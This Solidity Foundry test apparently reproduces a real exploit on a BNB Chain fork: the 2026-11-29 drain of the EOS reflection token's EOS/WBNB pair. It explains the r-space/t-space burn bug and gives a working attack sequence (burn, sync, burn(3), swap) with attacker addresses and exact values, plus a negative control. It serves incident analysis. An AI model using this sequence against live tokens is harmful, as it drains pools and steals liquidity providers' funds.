// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.19;

import {Test} from "forge-std/Test.sol";
import {console} from "forge-std/console.sol";

// EOS (EyeOnTheSky) reflection-burn pool-drain PoC (BNB Chain, 2026-11-29)
//
// Reproduces the realized loss end to end on an archival fork. The attacker holds a tiny real EOS
// balance, calls the token's public burn to collapse the EOS/WBNB pair's effective reserve, bakes
// the deflated reserve in with pair.sync(), then swaps against it to take the pair's entire WBNB.
// Every protocol call is a typed call on the real verified contracts. No mocks, no vm.store, no
// vm.prank of a protocol identity, no opaque calldata replay, no deal() of EOS.
//
// @Incident
// EOS, a reflection BEP20 on BNB Chain, was attacked on 2026-11-29. SlowMist reported ~$68.7K.
//   Attacker EOA     : https://bscscan.com/address/0x0afCc6720f438907Ca3bEfc24df9036984AE7311
//   Attacker holder  : https://bscscan.com/address/0xc716052513EE76914f63d1Cb983C881b6F6090A7
//   EOS token        : https://bscscan.com/address/0x6b9fb752ac6b37c20e975b2f5ffb38806be16a7e
//   EOS/WBNB pair    : https://bscscan.com/address/0x8835e92544313abdbd80d3fcd09239c7ddfc4b36
//   Exploit tx       : https://bscscan.com/tx/0xd5a678978cfece2a1a6d31696d2e92af4be6a0e57e29f12000d138296a8679fd
//
// @Root cause
// EOS is a reflection token: real balances live in r-space (_rOwned), scaled by a large rate
// (rate = _rTotal / _tTotal), and balanceOf(a) = _rOwned[a] / rate. The public burn(uint256)
// forwards straight to _burn(msg.sender, value):
//
//     function _burn(address _who, uint256 _value) internal {
//         require(_value <= _rOwned[_who]);        // _value bounded by the r-space balance
//         _rOwned[_who] = _rOwned[_who].sub(_value);
//         _tTotal = _tTotal.sub(_value);           // same raw _value subtracted from t-space supply
//         emit Transfer(_who, address(0), _value);
//     }
//
// The bound is in r-space but the same raw _value is subtracted from _tTotal, which is a t-space
// quantity. Because rate is on the order of 1e53, any non-zero real balance gives an _rOwned far
// larger than the whole t-space supply, so a holder of dust EOS can pass a _value near _tTotal and
// drive _tTotal to ~1. That spikes rate, and the pair's balanceOf (its _rOwned / rate) collapses to
// 1 wei. burn, the pair's sync and the pair's swap are all public with no role or whitelist.
//
// @Reconstruction
// Fork the bsc alias at block 136510890, one block before the exploit tx, inheriting the settled
// pair (681556.43 EOS / 124.70 WBNB) and the attacker's real pre-held EOS. The attacker's seed is
// genuine, permissionlessly-acquired on-chain state: the holder contract bought EOS from a DEX in
// 2021 (block 7615321, from distributor 0x44691b3f) when the token's transfer fee was 0. The token
// now carries a 600x fee (every taxed transfer underflows and reverts), so the seed cannot be
// re-bought from the pool today; per that constraint the PoC seeds only the attacker's real EOS and
// never deal()s EOS. The attack path is replayed with typed calls as the real attacker identity:
//   burn(692849680681943412647198)  collapses _tTotal, pair EOS balance drops to 1 wei
//   pair.sync()                     bakes the deflated reserve0 = 1 in
//   burn(3)                         flips the _getCurrentSupply guard, reflating the pair's own
//                                   balance to 6821.34 EOS while cached reserve0 stays 1
//   pair.swap(0, reserve1-1, ...)   the reflated balance over the stale reserve is credited as
//                                   amount0In, satisfying k, and pays out the pair's whole WBNB
//
// @Result
// The attacker spends no WBNB and nets 124.702548070145220571 WBNB (~$68.7K headline, estimate; the
// asserted figure is the measured on-chain amount). The negative control runs the same drain swap
// without the burn manipulation: with no deflated reserve and no reflated pair balance there is no
// amount in, the pair rejects the swap, and the attacker nets zero, which isolates the
// reflection-burn unit confusion as the drain vector.
//
// @Run
// forge test --contracts src/test/2026-11/EOS_exp.sol -vv

interface IEOS {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function burn(uint256) external;
}

interface IWBNB {
    function balanceOf(address) external view returns (uint256);
}

interface IPair {
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
    function sync() external;
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

contract EOS_exp is Test {
    IEOS internal constant EOS = IEOS(0x6B9Fb752ac6b37C20E975B2f5fFB38806Be16a7E);
    IWBNB internal constant WBNB = IWBNB(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    IPair internal constant PAIR = IPair(0x8835E92544313ABdBd80d3Fcd09239c7ddFC4b36);

    // Real attacker holder contract. Holds EOS bought on the open market in 2021 (fee was 0 then).
    address internal constant ATTACKER = 0xC716052513EE76914F63d1cB983C881b6f6090a7;

    // first burn value as used on-chain; bounded by the attacker's r-space balance, ~= _tTotal
    uint256 internal constant BURN_COLLAPSE = 692_849_680_681_943_412_647_198;

    function setUp() public {
        vm.createSelectFork("bsc", 136_510_890);
    }

    function testExploit() public {
        uint256 wbnbBefore = WBNB.balanceOf(ATTACKER);
        (uint112 r0, uint112 r1,) = PAIR.getReserves();
        console.log("pair reserves  EOS :", uint256(r0));
        console.log("pair reserves  WBNB:", uint256(r1));
        console.log("attacker EOS seed  :", EOS.balanceOf(ATTACKER));
        console.log("attacker WBNB start:", wbnbBefore);

        vm.startPrank(ATTACKER);

        // 1. collapse the t-space supply with the r-space-bounded burn
        EOS.burn(BURN_COLLAPSE);
        console.log("pair EOS after burn:", EOS.balanceOf(address(PAIR)));

        // 2. bake the deflated EOS reserve into the pair
        PAIR.sync();
        (uint112 s0, uint112 s1,) = PAIR.getReserves();
        console.log("synced reserve EOS :", uint256(s0));

        // 3. reflate the pair's own balance above the stale reserve (phantom amount0In source)
        EOS.burn(3);
        console.log("pair EOS reflated  :", EOS.balanceOf(address(PAIR)));

        // 4. drain the pair's WBNB against the collapsed reserve
        (, uint112 r1Now,) = PAIR.getReserves();
        PAIR.swap(0, uint256(r1Now) - 1, ATTACKER, "");

        vm.stopPrank();

        uint256 gained = WBNB.balanceOf(ATTACKER) - wbnbBefore;
        console.log("attacker WBNB gain :", gained);

        // measured on-chain drain
        assertEq(gained, 124_702_548_070_145_220_571, "WBNB drain mismatch");
        emit log_named_decimal_uint("Attacker WBNB profit", gained, 18);
    }

    // Without the reflection-burn manipulation, there is no deflated reserve and no reflated pair
    // balance to credit as input, so the drain swap has no amount in and the pair rejects it. The
    // attacker nets nothing. The burn sequence is what turns the pair's own balance into phantom
    // input and lets the same swap pass.
    function testNegativeControl() public {
        (, uint112 r1,) = PAIR.getReserves();
        vm.prank(ATTACKER);
        vm.expectRevert(bytes("Pancake: INSUFFICIENT_INPUT_AMOUNT"));
        PAIR.swap(0, uint256(r1) - 1, ATTACKER, "");
    }
}
